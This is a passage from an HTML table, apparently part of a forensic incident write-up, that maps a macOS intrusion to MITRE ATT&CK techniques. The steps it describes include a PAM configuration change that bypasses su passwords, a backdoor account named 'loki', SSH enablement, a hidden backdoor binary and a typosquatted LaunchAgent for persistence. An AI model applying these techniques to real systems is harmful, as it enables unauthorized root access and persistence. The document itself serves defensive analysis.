      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Modify Authentication Process: Pluggable Authentication Modules</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1556.003</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The attacker modified the macOS <b>PAM configuration</b> file for <b>su</b> (replacing <b>pam_rootok.so</b> with <b>pam_permit.so</b>) to bypass password verification and gain a <b>root shell</b>.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Persistence</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Create Account: Local Account</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1136.001</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">After gaining <b>root privileges</b>, the attacker created a new backdoor user named <b>loki</b> via the <b>sysadminctl</b> command.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Lateral Movement</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Remote Services: SSH</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1021.004</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The attacker enabled the <b>com.openssh.sshd</b> service and successfully established an <b>SSH connection</b> to the machine.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Persistence / Privilege Escalation</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Valid Accounts: Local Accounts</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1078.003</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The attacker utilized the newly created backdoor account <b>loki</b> to legitimately log into the system via <b>SSH</b>, bypassing normal anomaly detections.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Defense Evasion</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Hide Artifacts: Hidden Files and Directories</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1564.001</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The attacker concealed the final <b>Demsty backdoor</b> executable inside a hidden Unix directory path (<b>/Users/loki/.local/bin/sysetmd</b>).</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Persistence</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Create or Modify System Process: Launch Agent</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1543.001</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The attacker dropped the malicious <b>LaunchAgent</b> <b>com.appule.sysetmd.plist</b> to run the <b>b4ckdoor malware</b> upon user login.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Defense Evasion</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Masquerading: Match Legitimate Name or Location</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1036.005</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The attacker used <b>typosquatting</b> names like <b>appule</b> (Apple) and <b>sysetmd</b> (systemd) for the LaunchAgent to hide in plain sight.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Discovery</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">System Information Discovery</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1082</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">As a known behavior of the <b>Demsty malware family</b> identified in the triage, the backdoor collects <b>system metadata</b> (OS version, hardware specs) to send to the <b>C2 server</b>.</td>
    </tr>
  </tbody>
</table>
